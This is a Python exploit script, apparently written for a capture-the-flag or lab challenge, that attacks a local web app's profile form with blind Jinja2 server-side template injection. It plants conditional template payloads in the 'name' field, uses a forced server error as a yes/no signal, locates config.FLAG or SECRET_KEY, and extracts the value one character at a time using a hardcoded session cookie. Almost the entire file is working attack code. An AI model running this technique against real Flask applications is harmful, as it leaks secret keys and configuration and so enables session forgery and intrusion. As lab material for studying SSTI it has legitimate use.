import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def check(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

# Baseline
print("[*] Baseline check...")
if not check("{% if 1==1 %}" + TRIGGER + "{% endif %}"):
    print("[-] TRUE broken"); sys.exit(1)
if check("{% if 1==2 %}{{1}}{% endif %}"):
    print("[-] FALSE broken"); sys.exit(1)
print("[+] Baseline OK")

# Strategy: skip |length entirely, just probe character by character until no match
# First determine which path actually holds the flag
print("\n[*] Finding flag storage path...")
candidates = [
    "config.FLAG",
    "request.application.config.FLAG",
    "config.SECRET_KEY",
    "config.flag",
    "request.application.config.SECRET_KEY",
]

FLAG_PATH = None
for path in candidates:
    # Check existence with truthy test
    p = "{% if " + path + " %}" + TRIGGER + "{% endif %}"
    if check(p):
        print(f"  [+] {path} exists and truthy")
        FLAG_PATH = path
        break
    else:
        print(f"  [-] {path} falsy or missing")

if not FLAG_PATH:
    print("[-] No flag path found")
    sys.exit(1)

print(f"\n[*] Using path: {FLAG_PATH}")

# Extract without |length - probe until we hit a position where NO char matches
# This means we've gone past the end of the string
print("\n[*] Extracting flag (no |length, boundary detection)...")
extracted = ""
charset = string.printable.strip()
MAX_LEN = 200

for pos in range(MAX_LEN):
    found_char = False
    for c in charset:
        # Skip chars that break template syntax
        if c in ("'", '"', '\\', '{', '}', '%'):
            continue
        
        p = "{% if " + FLAG_PATH + "[" + str(pos) + "] == '" + c + "' %}" + TRIGGER + "{% endif %}"
        if check(p):
            extracted += c
            print(f"  [{pos}] = '{c}' -> {extracted}")
            found_char = True
            break
    
    if not found_char:
        # Try special chars with double-quote wrapping
        for c in ("'", '"', '\\', '{', '}', '%'):
            if c == '"':
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "\'" %}' + TRIGGER + '{% endif %}'
            elif c == "'":
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "\\"\'" %}' + TRIGGER + '{% endif %}'  
            else:
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "' + c + '" %}' + TRIGGER + '{% endif %}'
            if check(p):
                extracted += c
                print(f"  [{pos}] = '{c}' (special) -> {extracted}")
                found_char = True
                break
        
        if not found_char:
            print(f"  [{pos}] No match -> end of string")
            break

print(f"\n[+] EXTRACTED: {extracted}")
print(f"[+] Length: {len(extracted)}")

# Verify full string if we got something reasonable
if len(extracted) > 3:
    # Build verification using concatenation to avoid quote issues
    safe_extracted = extracted.replace("'", "\\'")
    vp = "{% if " + FLAG_PATH + " == '" + safe_extracted + "' %}" + TRIGGER + "{% endif %}"
    if check(vp):
        print("[+] Full string verification PASSED")
    else:
        print("[-] Full string verification FAILED (partial extraction)")
elif len(extracted) <= 3 and FLAG_PATH == "config.FLAG":
    print("[!] Short value from config.FLAG, trying request.application.config.FLAG...")
    # Retry with alternative path
    ALT_PATH = "request.application.config.FLAG"
    p = "{% if " + ALT_PATH + " %}" + TRIGGER + "{% endif %}"
    if check(p):
        print(f"  [+] {ALT_PATH} also exists")
        extracted2 = ""
        for pos in range(MAX_LEN):
            found = False
            for c in charset:
                if c in ("'", '"', '\\', '{', '}', '%'):
                    continue
                p2 = "{% if " + ALT_PATH + "[" + str(pos) + "] == '" + c + "' %}" + TRIGGER + "{% endif %}"
                if check(p2):
                    extracted2 += c
                    print(f"  [{pos}] = '{c}' -> {extracted2}")
                    found = True
                    break
            if not found:
                print(f"  [{pos}] No match -> end")
                break
        print(f"\n[+] ALT EXTRACTED: {extracted2}")

print("\n[*] Done")
